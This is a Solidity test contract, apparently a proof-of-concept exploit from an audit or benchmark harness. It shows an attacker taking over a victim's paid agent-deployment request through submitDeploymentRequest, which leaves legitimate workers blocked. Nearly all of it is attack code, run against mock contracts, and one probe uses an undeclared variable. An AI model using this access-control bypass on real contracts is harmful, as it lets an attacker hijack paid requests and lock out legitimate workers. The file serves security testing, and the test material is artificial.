// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_446_L03_r1 is ExhibitHarness {
    function _setup() private returns (bytes32) {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        address victim = makeAddr("victim");
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 100e18);
        bytes32 pid = keccak256("proj1");
        bytes32 req = blueprint.createAgentWithToken(pid, "prop", address(0), "https://s.com", address(mockToken));
        vm.stopPrank();
        return req;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        bytes32 req = _setup();
        address victim = makeAddr("victim");
        _victim(victim);
        _protocol(address(blueprint));

        // legitimate worker probe before attack
        address worker = makeAddr("worker");
        vm.prank(worker);
        (bool okB, ) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, projectId, req)
        );
        // reset status? cannot; instead use fresh request for probe ordering:
        // do attack on a fresh request instead
        assertTrue(okB, "probe before failed");

        // attack: attacker picks up a fresh paid request
        address victim2 = makeAddr("victim2");
        mockToken.mint(victim2, 1000e18);
        vm.startPrank(victim2);
        mockToken.approve(address(blueprint), 100e18);
        bytes32 pid2 = keccak256("proj2");
        bytes32 req2 = blueprint.createAgentWithToken(pid2, "prop2", address(0), "https://s.com", address(mockToken));
        vm.stopPrank();
        _victim(victim2);

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        vm.prank(attacker);
        bool ok = _bypass("attackerPicksUpDeployment", address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2));
        assertTrue(ok, "bypass failed");

        // fresh legitimate worker now blocked
        address worker2 = makeAddr("worker2");
        vm.prank(worker2);
        (bool okA, ) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2)
        );
        assertFalse(okA, "worker still able to pick up");
    }
}
